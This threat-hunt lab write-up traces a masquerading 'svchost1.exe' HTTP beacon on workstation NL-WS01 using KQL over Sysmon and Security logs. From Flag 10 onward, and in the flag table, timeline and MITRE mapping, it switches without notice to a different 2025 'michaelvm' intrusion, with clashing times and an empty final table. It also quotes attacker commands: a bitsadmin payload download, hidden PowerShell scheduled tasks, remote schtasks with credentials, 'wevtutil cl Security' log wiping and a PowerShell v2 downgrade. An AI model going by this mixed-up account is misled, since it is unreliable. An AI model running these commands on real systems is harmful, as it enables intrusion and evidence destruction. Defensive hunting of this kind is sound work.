# 🕵️‍♀️ Threat Hunt Report: **Wrong Shell**

Analyst: Busayo O

Date Completed: 2026-11-07

Environment Investigated: NL-WS01 (10.1.10.4) - Windows Workstation - sarah.cole

Timeframe: 15 Oct 2026, 10:00 - 17:00 UTC

## 🧠 Scenario Overview

Pacific Watch SOC received two reports on the morning of 15 October 2026. An IT administrator flagged unusual outbound HTTP traffic from workstation NL-WS01, noting repeated connections to an unfamiliar domain. Separately, the workstation's assigned employee reported receiving a suspicious email containing a link she may have clicked for Netflix around the same time. The workstation belongs to sarah.cole in the corporate office. Initial triage confirms the outbound traffic is still active at the time of handover. No security alerts were triggered despite the reported activities. The environment was equipped with Sysmon and Windows Security audit logging, with all telemetry ingested into an Azure Log Analytics workspace.


---

## 🎯 Executive Summary
The investigation revealed a potential workstation compromise involving unauthorized remote access, malicious process execution, credential collection, registry-based persistence, and HTTP-based command-and-control (C2) communication. Investigation indicated activity consistent with post-exploitation frameworks and hands-on-keyboard intrusion techniques, including the masquerading of malicious executables as legitimate Windows processes.
The investigation leveraged Kusto Query Language (KQL), Sysmon telemetry, and Windows Security event logs to identify indicators of compromise (IOCs), establish the attack timeline, determine the extent of the potential compromise, and identify security detection gaps.
The primary objective was to reconstruct the adversary's activities and provide actionable findings to support incident response, remediation, and improved security detection capabilities.


---

## ✅ Completed Flags

| Flag # | Objective | Value |
|--------|-----------|-------|
| **Start** | First suspicious machine | `michaelvm` |
| **1** | The Suspicious Process | `"powershell.exe" -ExecutionPolicy Bypass -File "C:\Users\Mich34L_id\CorporateSim\Investments\Crypto\wallet_gen_0.ps1"` |
| **2** | Recon binary hash (SHA256) | `badf4752413cb0cbdc03fb95820ca167f0cdc63b597ccdb5ef43111180e088b0` |
| **3** | Sensitive document accessed | `QuarterlyCryptoHoldings.docx` |
| **4** | Last access timestamp | `2025-06-16T06:12:28.2856483Z` |
| **5** | bitsadmin command | `"bitsadmin.exe" /transfer job1 https://example.com/crypto_toolkit.exe C:\Users\MICH34~1\AppData\Local\Temp\market_sync.exe"` |
| **6** | Suspicious payload | `ledger_viewer.exe` |
| **7** | mshta command | `"mshta.exe" C:\Users\MICH34~1\AppData\Local\Temp\client_update.hta"` |
| **8** | SHA1 of ADS payload | `801262e122db6a2e758962896f260b55bbd0136a` |
| **9** | Registry autorun path | `HKEY_CURRENT_USER\S-1-5-21-2654874317-2279753822-948688439-500\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` |
| **10** | Scheduled task name | `MarketHarvestJob` |
| **11** | Lateral movement target | `centralsrvr` |
| **12** | Lateral movement timestamp | `2025-06-17T03:00:49.525038Z` |
| **13** | Targeted file hash (SHA256) | `b4f3a56312dd19064ca89756d96c6e47ca94ce021e36f818224e221754129e98` |
| **14** | Exfiltration process MD5 | `2e5a8590cf6848968fc23de3fa1e25f1` |
| **15** | Final exfil destination IP | `104.22.69.199` |
| **16** | PowerShell downgrade timestamp | `2025-06-18T10:52:59.0847063Z` |
| **17** | Log clearing timestamp | `2025-06-18T10:52:33.3030998Z` |

---
## Flag by Flag

### Starting Point – Identifying the Initial System

**Objective:**
Determine where to begin hunting based on provided indicators.

**Intel Given:**
- Activity duration: 2–3 days

- Executables ran from the Temp directory

- Timeframe centers around June 15, 2025

**Identified System:**
michaelvm

**Reasoning:**
Using the provided telemetry, michaelvm showed process execution from the Temp folder and matched the 2–3 day window:

- First seen: 2025-06-14 15:38:45

- Last seen: 2025-06-16 15:03:01

This aligns with the operational timeline in question.

**KQL Query Used:**
```
DeviceProcessEvents
| where Timestamp between (datetime(2025-06-13) .. datetime(2025-06-17))
| where ProcessCommandLine has @"\AppData\Local\Temp"
| where ProcessCommandLine has "exe"
| project Timestamp, DeviceName, InitiatingProcessFileName, FileName, FolderPath, ProcessCommandLine, ReportId
| summarize Count = count() by DeviceName
| sort by Count desc
```
<img width="327" height="763" alt="f098f6d9-0078-4330-bcf1-0cebd8431a66" src="https://github.com/user-attachments/assets/f99b60f6-4ed3-4991-a100-4319d8927c0a" />

<img width="618" height="860" alt="d3647d80-ad50-4063-8049-6b41c24e5a59" src="https://github.com/user-attachments/assets/ada9a90a-05fe-430c-97fa-f5d585b999a1" />


### 🪪 Flag 1 – The Suspicious Process

**Objective:**
Network logs from NL-WS01 show repeated outbound connections to external addresses. Identify the process responsible for this traffic.

**What to Hunt:**
Outbound connections in SysmonNetwork_CL (Event ID 3) from NL-WS01 grouped by Image, to find which process is making repeated external connections. Compare each process name against its expected path: a system process such as svchost.exe should only run from \Windows\System32\, so a copy launched from a user folder like Downloads is a red flag.

**Identified Activity:**
\Users\sarah.cole.NL-WS01\Downloads\svchost1.exe (PID 6468) made 27 outbound connections to the external addresses 5.182.33.151 and 185.196.9.213 over port 80. The legitimate \Windows\System32\svchost.exe made 3,792 connections in the same window, so the beacon is easy to miss by volume alone. It stands out only when you check the image path and name.

**Why It Matters:**
The process svchost1.exe at PID 6468 maintained persistent outbound connections to 5.182.33.151 and 185.196.9.213 over port 80. The name mimics the legitimate Windows service svchost.exe, but the real service never runs from a user's Downloads folder

**KQL Query Used:**
```SysmonNetwork_CL
| where OriginalTime between (datetime(2026-10-15 10:00:00) .. datetime(2026-10-15 17:00:00))
| where Computer contains "NL-WS01"
| summarize ConnectionCount=count() by Image
| order by ConnectionCount desc

```
<img width="1212" alt="image" src="https://i.imgur.com/uDMlQ5M.png" />


### 🛰️ Flag 2 – C2 Domain

**Objective:**
DNS query logs from the host reveal the domain the suspicious process is resolving. What domain is the beacon reaching?

**What to Hunt:**
DNS lookups from svchost1.exe in SysmonDNS_CL (Event ID 22). QueryName gives the domain and QueryResults gives the IPs returned, which you then match against the destinations in SysmonNetwork_CL

**Identified Activity:**
svchost1.exe resolved egravy.com three times during the session, at 10:07:51, 10:22:20 and 10:34:22 UTC. Each lookup returned both 5.182.33.151 and 185.196.9.213, the same two addresses the beacon connects to over port 80. It was the only domain the beacon resolved.

**Why It Matters:**
The beacon resolved egravy.com three times during the session (10:07:51, 10:22:20, 10:34:22), each query returning both C2 addresses. The domain egravy.com has no legitimate association with the host or its user. It served as the sole DNS resolution target for the beacon throughout the session.

**KQL Query Used**
```
SysmonDNS_CL
| where OriginalTime between (datetime(2026-10-15 10:00:00) .. datetime(2026-10-15 17:00:00))
| where Computer contains "NL-WS01"
| where Image endswith "svchost1.exe"
| project OriginalTime, QueryName, QueryResults, Image
| order by OriginalTime asc
```
<img width="1212" alt="image" src="https://i.imgur.com/9D9UOvV.png" />


### 📄 Flag 3 – C2 Addresses

**Objective:**
The C2 domain resolves to two IP addresses. The beacon alternates between them across its connections. Identify every external IP the beacon contacts

**What to Hunt:**
Destination IPs for the beacon's connections in SysmonNetwork_CL, filtered to svchost1.exe. They are Cross-check against the QueryResults. The C2 domain returned in SysmonDNS_CL.

**Identified Activity:**
svchost1.exe connected to two addresses only: 5.182.33.151 (20 connections) and 185.196.9.213 (7 connections), both on port 80. These are the same two addresses egravy.com resolved to, and the beacon alternates between them across its connections.

**Why It Matters:**
Two addresses behind one domain points to redundant C2 servers, so blocking only one would not cut the channel. Both are tied to known Havoc C2 infrastructure shared across campaigns. Block both at the perimeter and search for them in other hosts' network logs.

**KQL Query Used:**
```
SysmonNetwork_CL
| where OriginalTime between (datetime(2026-10-15 10:00:00) .. datetime(2026-10-15 17:00:00))
| where Computer contains "NL-WS01"
| where Image endswith "svchost1.exe"
| where DestinationIp in ("5.182.33.151", "185.196.9.213")
| summarize ConnectionCount=count() by DestinationPort
| order by ConnectionCount desc 
```
<img width="1212" alt="image" src="https://i.imgur.com/I2GNqHS.png" />


### ⏱️ Flag 4 – Transport Channel

**Objective:**
All beacon connections use the same destination port. What port does the C2 traffic uses?

**What to Hunt:**
The distinct DestinationPort values for the beacon process in SysmonNetwork_CL.

**Identified Activity:**
svchost1.exe sent all its traffic to 5.182.33.151 and 185.196.9.213 on TCP port 80 only

**Why It Matters:**
Port 80 (HTTP) is a common choice for C2 traffic because it blends with legitimate browsing and is rarely blocked by egress filters. The lack of TLS (port 443) means the C2 traffic content is visible to any network monitoring between the host and the destination, though in this environment no network-level inspection caught it.

**KQL Query Used** 
```
SysmonNetwork_CL
| where OriginalTime between (datetime(2026-10-15 10:00:00) .. datetime(2026-10-15 17:00:00))
| where Computer contains "NL-WS01"
| where Image endswith "svchost1.exe"
| distinct DestinationPort
```
<img width="1212" alt="image" src="https://i.imgur.com/iLpHUYT.png" />


### ⚙️ Flag 5 – Delivery Application

**Objective:**
Trace the beacon backward to find which application delivered and launched it, which shows how it got onto the workstation

**What to Hunt:**
The process creation event for svchost1.exe in SysmonProcess_CL, focusing on ParentImage and CommandLine. A malicious file in Downloads whose parent is a browser or email client points to the delivery route

**Identified Activity:**
At 10:07:52 UTC, NL-WS01\sarah.cole ran \Users\sarah.cole.NL-WS01\Downloads\svchost1.exe with \Program Files (x86)\Microsoft\Edge\Application\msedge.exe as the parent. That's two seconds before the beacon's first DNS lookup of egravy.com at 10:07:54 UTC. The file sat in the user's Downloads folder and was started from the browser

**Why It Matters:**
Microsoft Edge (msedge.exe) spawned svchost1.exe directly, indicating the file was downloaded and executed from the browser. This is consistent with a drive-by download or a direct file execution from a phishing link. The browser acts as the initial delivery vector.

**KQL Query Used:**
```
SysmonProcess_CL
| where Computer contains "NL-WS01"
| where Image contains "svchost1"
| project OriginalTime, Image, ParentImage, CommandLine, User, ProcessId, TerminalSessionId
```
<img width="1212" alt="image" src="https://i.imgur.com/rKJ0zm2.png" />


### 💾 Flag 6 – Execution Timestamp

**Objective:**
Determine the exact time the beacon process was created on NL-WS01 which fixes the start of malicious execution on the host and anchors the rest of the timeline..

**What to Hunt:**
The process creation event for svchost1.exe in SysmonProcess_CL, taking the earliest OriginalTime

**Identified Activity:**
\Users\sarah.cole.NL-WS01\Downloads\svchost1.exe was created at 10:07:52 UTC on 15 Oct 2026 under NL-WS01\sarah.cole, launched by msedge.exe. Its first DNS lookup of egravy.com followed at 10:07:54

**Why It Matters:**
The beacon process was created at 10:07:52 UTC, roughly three minutes after the attacker's first logon at 10:04:22. This short gap between access and execution suggests the attacker had the payload ready and knew exactly what to do once connected.

**KQL Query Used:**
```
SysmonProcess_CL
| where OriginalTime between (datetime(2026-10-15 09:30:00) .. datetime(2026-10-15 11:00:00))
| where Computer contains "NL-WS01"
| where Image endswith "svchost1.exe"
| summarize FirstCreated=min(OriginalTime)
| extend TimeUTC = format_datetime(FirstCreated, "HH:mm:ss")
```

<img width="1212" alt="image" src="https://i.imgur.com/Djq6Icp.png" />

### 📎 Flag 7 – Session Context

**Objective:**
Find the Windows session ID the beacon runs under, to show whether it's in an interactive user session or a non-interactive one such as session 0

**What to Hunt:**
The svchost1.exe process creation event in SysmonProcess_CL, reading the TerminalSessionId column

**Identified Activity**
The process creation row for PID 6468 shows TerminalSessionId = 2, running as NL-WS01\sarah.cole, created at 10:07:52.353 UTC (UtcTime). Session 2 is an interactive user session, not the services session.

**Why It Matters:**
Session 2 is an interactive user session, not the Session 0 service session where the real svchost.exe operates. Legitimate Windows services launched by services.exe always run in Session 0 under the SYSTEM account.Real svchost.exe service hosts run in session 0, so a svchost-named process in session 2 is a clear masquerading indicator. It also shows the beacon runs inside sarah.cole's logged-in desktop session, so the operator's commands execute with her interactive context

**KQL Query Used**:
```
SysmonProcess_CL
| where OriginalTime between (datetime(2026-10-15 09:30:00) .. datetime(2026-10-15 11:00:00))
| where Computer contains "NL-WS01"
| where Image endswith "svchost1.exe"
| project OriginalTime, ProcessId, TerminalSessionId, User, ParentImage
```

<img width="1212" alt="image" src="https://i.imgur.com/qN9AHwB.png" />

### 🗂️ Flag 8 – Process Legitimacy

**Objective:**
Decide whether svchost1.exe is a genuine Windows service host or a masquerading binary, by comparing it with how the real svchost.exe behaves

**What to Hunt:**
The process attributes that are fixed for the real service host: path, parent, session and account. Any mismatch is a masquerading indicator.

**Identified Activity:**
| Attribute | Real svchost.exe | This instance |
|--------|-----------|-------|
| Path | C:\Windows\System32\ | \Users\sarah.cole.NL-WS01\Downloads\svchost1.exe |
| Name | svchost.exe | svchost1.exe |
| Parent | services.exe | msedge.exe |
| Session | 0 | 2 |
| Account | SYSTEM or another service account | NL-WS01\sarah.cole |
| Integrity | System | Medium |
| Network |Windows service traffic | Port 80 beaconing to egravy.com |

**Why It Matters:**

The process fails every characteristic of a legitimate svchost.exe instance. Any one mismatch would be suspicious, and five together make this a masquerading binary. The name was chosen to blend into a process list. Real service hosts are the most numerous processes on a Windows machine so an analyst skimming Task Manager or logs could pass over a lookalike. The reliable detections are behavioural: alert on svchost-named processes outside System32, with a parent other than services.exe, or in a non-zero session. MITRE T1036.005 (Masquerading: Match Legitimate Name or Location).

**KQL Query Used:**
```
SysmonProcess_CL
| where OriginalTime between (datetime(2026-10-15 09:30:00) .. datetime(2026-10-15 11:00:00))
| where Computer contains "NL-WS01"
| where Image has "svchost"
| summarize count() by Image, ParentImage, User, TerminalSessionId
```
<img width="1212" alt="image" src="https://i.imgur.com/t2gunQ9.png" />


### 🗝️ Flag 9 – Attacker Source

**Objective:**
Logon events (Event ID 4624) from NL-WS01 show multiple external IP addresses connecting during the window. One IP appears shortly before the beacon starts and carries a distinctive workstation identifier. Identify which external IP the attacker connected from?

**What to Hunt:**
Successful external logons (Event ID 4624) in SecurityEvent_CL, grouped by IpAddress and WorkstationName, then compared against the beacon's start time

**Identified Activity:**
Only 187.15.135.77 has a distinctive name, kali, and its RDP logon at 10:04:29 comes about three minutes before the beacon started at 10:07:52
| IP | WorkStation name | Logon Type/ First Logon (UTC)  | 
|--------|-----------|-------|
| 84.233.199.115 | DESKTOP-AMOL2RQ | 3/ 10:00:57 | 
| 187.15.135.77 | Kali | 3/ 10:04:22 |
| 187.14.57.251 | DESKTOP-AMOL2RQ | 3/10:36:32 |

**Why It Matters:**
The attacker authenticated from 187.15.135.77 at 10:04:22 UTC via NTLM, followed by a Negotiate session from the same IP seconds later. The three-minute gap between logon and beacon execution is consistent with a human operator downloading and launching a payload manually.

**KQL Query Used:**
```
SecurityEvent_CL
| where OriginalTime between (datetime(2026-10-15 10:00:00) .. datetime(2026-10-15 17:00:00))
| where Computer contains "NL-WS01" and EventID == 4624
| where not(ipv4_is_private(IpAddress)) and IpAddress !in ("-", "::1", "127.0.0.1", "")
| summarize FirstLogon=min(OriginalTime), Logons=count() by IpAddress, WorkstationName, LogonType
| order by FirstLogon asc
```
<img width="1212" alt="image" src="https://i.imgur.com/OL6qZgu.png" />

### ⏰ Flag 10 – Scheduled Task Execution

**Objective:**
Validate the scheduled task that launches the attacker’s payload.

**What to Hunt:**
Track the creation of scheduled tasks (schtasks.exe) with suspicious names or pointing to staging directories (e.g., Temp).

**Identified Scheduled Task:**

- Task Name: MarketHarvestJob

- Command Line: schtasks /Create /SC ONLOGON /TN "MarketHarvestJob" /TR powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File "C:\Users\MICH34~1\AppData\Local\Temp\client_update.hta" /RL HIGHEST /F

- Folder Path: C:\Windows\System32\schtasks.exe

- Initiating Process: cmd.exe launched by powershell.exe

- Device: michaelvm

- Timestamp: 2025-06-15T19:52:39

**Why It Matters:**
The attacker created a scheduled task named MarketHarvestJob to persistently execute a malicious HTA file using powershell.exe. This task triggers on user logon, ensuring the payload re-executes even after reboots — a common persistence mechanism seen in fileless malware deployments.

**Note:** The command uses multiple evasion techniques: -WindowStyle Hidden, -ExecutionPolicy Bypass, and placement in a trusted Temp directory to blend in and reduce detection risk.

**KQL Query Used:**
```
DeviceProcessEvents
| where Timestamp > datetime("2025-06-16T06:41:24.1068836Z")
| where DeviceName == "michaelvm"
| where FileName contains "schtask"
| project Timestamp, DeviceName, FileName, FolderPath, ProcessCommandLine, InitiatingProcessCommandLine, InitiatingProcessParentFileName
```

<img width="1655" height="525" alt="e607b4d1-a060-40e5-a3ce-ec0a64c76e15" src="https://github.com/user-attachments/assets/a70760a0-4f63-4155-9cd0-2762cd92e1d4" />



### 🧭 Flag 11 – Target of Lateral Movement

**Objective:**
Identify which remote machine the attacker pivoted to after compromising the initial host.

**What to Hunt:**
Search for remote command-line operations, especially those involving /S and /U flags (remote system and user) within tools like schtasks.exe or wmic.exe.

**Identified Lateral Movement Target:**

- Remote System: centralsrvr

- Command Line: schtasks.exe /Create /S centralsrvr /U centralsrvr\\adminuser /P ********** /TN RemoteC2Task /TR "powershell.exe -ExecutionPolicy Bypass -File C:\\Users\\Public\\C2.ps1" /SC ONLOGON

- Originating Host: michaelvm

- Initiating Process: powershell.exe

- Initiating Parent: RuntimeBroker.exe

- Timestamp: 2025-06-16T08:32:34.9799062Z

**Why It Matters:**
The attacker attempted to remotely schedule a task on centralsrvr using valid admin credentials. This suggests either credential theft or insider access. The use of a PowerShell C2 script (C2.ps1) and placement in C:\Users\Public\ points to a stealthy, fileless command-and-control strategy. This marks initial lateral movement, indicating the breach is spreading.

**KQL Query Used:**
```
DeviceProcessEvents
| where DeviceName == "michaelvm"
| where Timestamp > datetime("2025-06-16T06:41:24.1068836Z")
| where ProcessCommandLine has @"/U"
| where ProcessCommandLine has @"/S"
| project Timestamp, DeviceName, FileName, FolderPath, ProcessCommandLine, InitiatingProcessCommandLine, InitiatingProcessParentFileName
```
<img width="1435" height="783" alt="1fe6deca-9bc1-4dd5-bd00-1823d7645b4f" src="https://github.com/user-attachments/assets/f7b74394-73f6-4bc8-901a-ec64b1338d88" />


### ⏱️ Flag 12 – Lateral Move Timestamp

**Objective:**
Pinpoint the exact time that lateral movement to the second host occurred.

**What to Hunt:**
Review command-line executions targeting remote systems using /S and /U, especially via tools like schtasks.exe. Focus on the last known timestamp that initiated remote actions.

**Identified Execution Time:**

- Timestamp: 2025-06-17T03:00:49.525038Z

- Remote System Targeted: centralsrvr

- Originating Host: michaelvm

- Process Used: schtasks.exe

**Why It Matters:**
This timestamp marks the last recorded instance of lateral activity from the compromised michaelvm system. It provides a critical anchor point for reconstructing the adversary's timeline, containment actions, and correlation with further compromise events on centralsrvr.

**KQL Query Used:**
```
DeviceProcessEvents
| where DeviceName == "michaelvm"
| where Timestamp > datetime("2025-06-16T06:41:24.1068836Z")
| where ProcessCommandLine has @"/U"
| where ProcessCommandLine has @"/S"
| project Timestamp, DeviceName, FileName, FolderPath, ProcessCommandLine, InitiatingProcessCommandLine, InitiatingProcessParentFileName
```
<img width="1418" height="231" alt="b5c1c5a2-4086-4bd7-acdd-aa32f48c6000" src="https://github.com/user-attachments/assets/89e63654-2a16-405b-b9e6-aa92af7cdd04" />


### 📂 Flag 13 – Sensitive File Access

**Objective:**
Reveal which specific document the attacker targeted on the second host.

**What to Hunt:**
Search for access to high-value or confidential documents, particularly those that match known filenames or hashes from previous host compromises.

**Confirmed Sensitive File Accessed:**

- Filename: QuarterlyCryptoHoldings.docx

- SHA256 Hash: b4f3a56312dd19064ca89756d96c6e47ca94ce021e36f818224e221754129e98

- Folder Path: C:\Users\centralsrvrID\Documents\BoardMinutes\QuarterlyCryptoHoldings.docx

- Access Type: SensitiveFileRead

- Timestamp: 2025-06-17T22:23:24Z

- Target Host: centralsrvr

- Remote Session Origin: MICHA3L

**Why It Matters:**
The attacker specifically sought the same financial document (QuarterlyCryptoHoldings.docx) that was previously accessed on michaelvm. This continuity strongly implies the adversary had a defined financial motive and confirms lateral access was not opportunistic — it was goal-oriented data theft.

**KQL Queries Used:**
```
DeviceEvents
| where DeviceName == "centralsrvr"
| where Timestamp > datetime("2025-06-16T06:41:24.1068836Z")
| where FileName == "QuarterlyCryptoHoldings.docx"
| project Timestamp, DeviceName, ActionType, FileName, FolderPath, InitiatingProcessRemoteSessionDeviceName

DeviceFileEvents
| where DeviceName == "centralsrvr"
| where Timestamp > datetime("2025-06-16T06:41:24.1068836Z")
| where FileName == "QuarterlyCryptoHoldings.docx"
| project Timestamp, DeviceName, FileName, FolderPath, SHA256, InitiatingProcessRemoteSessionDeviceName
```
<img width="561" height="202" alt="a40dc9b7-1bd7-462b-9c88-a9f4e7d29a5e" src="https://github.com/user-attachments/assets/3ed4ade9-a9c2-4dac-a26d-ef0bdd17955b" />

<img width="788" height="196" alt="f60c94a2-c756-4ba3-8704-27d3ff921ea1" src="https://github.com/user-attachments/assets/0930c33e-4992-4961-beeb-75ce06098167" />



### ☁️ Flag 14 – Data Exfiltration Attempt

**Objective:**
Validate that outbound activity occurred, and determine which process was responsible for initiating the exfiltration.

**What to Hunt:**
Outbound network connections to cloud storage or paste services — particularly with valid InitiatingProcessMD5 values that point to suspicious or newly observed binaries.

**Confirmed Exfiltration Behavior:**

MD5 Hash: 2e5a8590cf6848968fc23de3fa1e25f1

**Remote URLs Accessed:**

- drive.google.com

- dropbox.com

- www.dropbox.com

- pastebin.com

**Remote Session Origin:** MICHA3L

**Device:** centralsrvr

**Timestamps:**

2025-06-17T22:23:24Z → Google Drive

2025-06-17T22:23:28Z → Dropbox (2 entries)

2025-06-17T22:23:31Z → Pastebin

**Why It Matters:**
The repeated outbound traffic to Google Drive, Dropbox, and Pastebin confirms that data was likely exfiltrated using trusted cloud services. The process responsible (based on the matching MD5) was consistently active across multiple destinations in rapid succession — indicating automation or scripted behavior.

This type of behavior is common in attacks involving:

- Command-and-control (C2) over legitimate platforms

- Data exfiltration masquerading as routine cloud traffic

- Anti-detection via encrypted TLS channels

**KQL Query Used:**
```
DeviceNetworkEvents
| where DeviceName == "centralsrvr"
| where Timestamp > datetime("2025-06-16")
| where RemoteUrl != ""
| where InitiatingProcessRemoteSessionDeviceName != ""
| project Timestamp, DeviceName, RemoteUrl, InitiatingProcessMD5, InitiatingProcessRemoteSessionDeviceName
```

<img width="1193" height="136" alt="f3440e1b-0787-4bbd-b0df-c9fa53fde588" src="https://github.com/user-attachments/assets/940171b9-78e2-448f-bf9c-e3a0d102d5da" />


### 🌐 Flag 15 – Destination of Exfiltration

**Objective:**
Identify the final IP address used for outbound data exfiltration.

**What to Hunt:**
Connections to remote IPs associated with unauthorized or public cloud services (e.g., Pastebin, Dropbox, Google Drive), often abused to exfiltrate sensitive data.

**Confirmed Exfiltration Endpoint:**

- Remote IP: 104.22.69.199

- Resolved Domain: pastebin.com

- Device: centralsrvr

- Session Origin: MICHA3L

- Timestamp: 2025-06-17T22:23:31Z

**Why It Matters:**
The IP 104.22.69.199 is associated with pastebin.com, a common data dump and exfiltration site abused by attackers due to its anonymity and accessibility. This connection marks the final confirmed outbound transmission, likely containing sensitive financial data previously accessed.

This finding validates:

- The attacker used Pastebin as an exfiltration destination.

- The same process that initiated connections to Google Drive and Dropbox (see Flag 14) also ended the operation here.

- Timeline correlation can help identify full data loss scope and inform incident containment and forensics review.

**KQL Query Used (with IP projection):**
```
DeviceNetworkEvents
| where DeviceName == "centralsrvr"
| where Timestamp > datetime("2025-06-16")
| where RemoteUrl != ""
| where RemoteIP != ""
| where InitiatingProcessRemoteSessionDeviceName != ""
| project Timestamp, DeviceName, RemoteUrl, RemoteIP, InitiatingProcessMD5, InitiatingProcessRemoteSessionDeviceName
```

<img width="1193" height="136" alt="1c33beda-2d23-421c-8212-dd1b6f98aaf2" src="https://github.com/user-attachments/assets/83abad89-3ceb-4cfa-b560-d96b8584436c" />



### 🧬 Flag 16 – PowerShell Downgrade Detection

**Objective:**
Detect the use of PowerShell version downgrade flags (-Version 2), often used to evade logging mechanisms like AMSI and Script Block Logging.

**What to Hunt:**
Command-line execution of powershell.exe with the -Version 2 parameter, which forces the session into legacy compatibility mode and bypasses modern security instrumentation.

**Confirmed Downgrade Attempt:**

- Timestamp: 2025-06-18T10:52:59.0847063Z

- Device: centralsrvr

- Command Line: powershell.exe -Version 2 -NoProfile -ExecutionPolicy Bypass -NoExit

- Remote Session Origin: MICHA3L

**Why It Matters:**
PowerShell v2 lacks critical security features such as:

- Script Block Logging

- AMSI Integration

- Module Logging

This downgrade attempt is a clear evasion tactic, often used in advanced persistent threat (APT) operations and red team simulations. Its presence strongly suggests an effort to avoid detection during payload execution or lateral scripting.

**KQL Query Used:**
```
DeviceProcessEvents
| where DeviceName == "centralsrvr"
| where ProcessCommandLine contains "-Version 2"
| project Timestamp, DeviceName, ProcessCommandLine, ProcessRemoteSessionDeviceName
```

<img width="700" height="138" alt="53744d85-908b-4392-8d19-a888e73a762b" src="https://github.com/user-attachments/assets/161779b7-258d-49ab-9f29-4f7edb2ec349" />


### 🧹 Flag 17 – Log Clearing Attempt

**Objective:**
Detect if the attacker attempted to clear system logs to destroy forensic evidence and cover their tracks.

**What to Hunt:**
Look for execution of: wevtutil cl Security

This command clears the Security Event Log, which contains crucial evidence such as logon events, privilege escalations, and policy changes.

**Confirmed Log Wipe Action:**

- Process: wevtutil.exe

- Command Line: wevtutil.exe cl Security

- Process Creation Timestamp: 2025-06-18T10:52:33.3030998Z

- Device: centralsrvr

- Remote Session Origin: MICHA3L

**Why It Matters:**
Clearing logs is an overt attempt to erase visibility into prior attacker activity. It’s often the last move before exfiltration or attacker exit, especially in hands-on-keyboard intrusions. This event signals a shift from persistence to cleanup and departure, and it must be treated as an urgent containment and recovery milestone.

**KQL Query Used:**
```
DeviceProcessEvents
| where DeviceName == "centralsrvr"
| where ProcessCommandLine contains "cl Security"
| project Timestamp, DeviceName, FileName, ProcessCommandLine, ProcessCreationTime, ProcessRemoteSessionDeviceName
```
<img width="436" height="195" alt="703a42c4-90d7-4cde-a55b-afff1197e0c2" src="https://github.com/user-attachments/assets/5ef30f00-e5d1-4758-a0c7-1320f34454ca" />



---

## 🔍 Timeline of Events

| **Timestamp (UTC)**                | **Event**                                                         | **Device**  | **Details**                                                      |
| ---------------------------------- | ----------------------------------------------------------------- | ----------- | ---------------------------------------------------------------- |
| **2025-06-14 15:38:45**            | First activity detected on `michaelvm`                            | michaelvm   | Initial signs of temp folder execution                           |
| **2025-06-15 (evening)**           | Scheduled Task created                                            | michaelvm   | `MarketHarvestJob` set to run client\_update.hta with PowerShell |
| **2025-06-16 05:56:59**            | Reconnaissance via `net group "Domain Admins"` command            | michaelvm   | SHA256: `badf4752413...` initiated from PowerShell               |
| **2025-06-16 06:12:28**            | Sensitive document accessed: `QuarterlyCryptoHoldings.docx`       | michaelvm   | From folder `Documents\BoardMinutes`                             |
| **2025-06-16 06:32:09**            | ADS-style DLL `investor_report.dll` dropped                       | michaelvm   | SHA1: `801262e122db...` in Temp folder                           |
| **2025-06-16 06:41:24**            | Registry persistence established via autorun key                  | michaelvm   | Key: `HKCU\...\Run` with value `WalletUpdater`                   |
| **2025-06-16 08:32:34**            | Lateral movement command to `centralsrvr` executed via `schtasks` | michaelvm   | Command targets `centralsrvr` using credentials                  |
| **2025-06-17 03:00:49**            | Last lateral movement command confirmed                           | michaelvm   | Final pivot toward `centralsrvr`                                 |
| **2025-06-17 22:23:24**            | Sensitive document accessed on `centralsrvr`                      | centralsrvr | `QuarterlyCryptoHoldings.docx` accessed remotely by `MICHA3L`    |
| **2025-06-17 22:23:28 – 22:23:31** | Data exfiltration attempts to: Google Drive, Dropbox, Pastebin    | centralsrvr | MD5: `2e5a8590cf68...`                                           |
| **2025-06-18 10:52:33**            | Event log clearing with `wevtutil cl Security`                    | centralsrvr | Attempt to wipe forensic evidence                                |
| **2025-06-18 10:52:59**            | PowerShell downgrade to v2 for evasion                            | centralsrvr | Likely to disable ScriptBlock/AMSI logging                       |


---

## 🧩 MITRE ATT&CK Mapping

| **Flag/Event**                       | **Tactic** (TA#)                | **Technique** (T#)                                      | **Details**                                                         |
| ------------------------------------ | ------------------------------- | ------------------------------------------------------- | ------------------------------------------------------------------- |
| **Initial PowerShell Execution**     | Execution (TA0002)              | T1059.001 – PowerShell                                  | Bypass flag used to execute `.ps1` script from user directory       |
| **Recon: Domain Admins Query**       | Discovery (TA0007)              | T1069.002 – Domain Groups                               | Recon via `net group "Domain Admins"` from PowerShell               |
| **Sensitive File Access**            | Collection (TA0009)             | T1005 – Data from Local System                          | Accessed `QuarterlyCryptoHoldings.docx` in `Documents\BoardMinutes` |
| **bitsadmin.exe Download**           | Command and Control (TA0011)    | T1105 – Ingress Tool Transfer                           | Used `bitsadmin.exe` to download a payload stealthily               |
| **Payload Drop: ledger\_viewer.exe** | Execution (TA0002)              | T1204.002 – User Execution: Malicious File              | Fake financial viewer dropped in Temp folder                        |
| **HTA Abuse via mshta.exe**          | Execution (TA0002)              | T1218.005 – mshta                                       | Used to execute malicious `client_update.hta`                       |
| **ADS DLL Drop**                     | Defense Evasion (TA0005)        | T1564.004 – Hidden Files and Directories: ADS           | DLL (`investor_report.dll`) mimicked hidden stream behavior         |
| **Registry Persistence**             | Persistence (TA0003)            | T1547.001 – Registry Run Keys                           | Added `WalletUpdater` entry to HKCU autorun                         |
| **Scheduled Task Creation**          | Persistence (TA0003), Execution | T1053.005 – Scheduled Task/Job: Scheduled Task          | `MarketHarvestJob` created for logon persistence                    |
| **Lateral Movement via schtasks**    | Lateral Movement (TA0008)       | T1021.003 – Remote Services: Windows Admin Shares       | schtasks used with `/S` to pivot to `centralsrvr`                   |
| **Remote Document Access**           | Collection (TA0009)             | T1213 – Data from Information Repositories              | Remote access to same financial doc from second host                |
| **Exfiltration to Pastebin/Cloud**   | Exfiltration (TA0010)           | T1048.003 – Exfiltration Over Alternative Protocol      | Exfil to Google Drive, Dropbox, Pastebin                            |
| **PowerShell Downgrade**             | Defense Evasion (TA0005)        | T1059.001 + T1562.001 – Input Capture + Disable Logging | Downgrade to PowerShell v2 to evade modern logging                  |
| **Log Clearing**                     | Defense Evasion (TA0005)        | T1070.001 – Clear Windows Event Logs                    | `wevtutil.exe cl Security` used prior to exit                       |


---

## 💠 Diamond Model Summary

| **Feature**        | **Details**                                                                                                                                                                                                                              |
| ------------------ | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
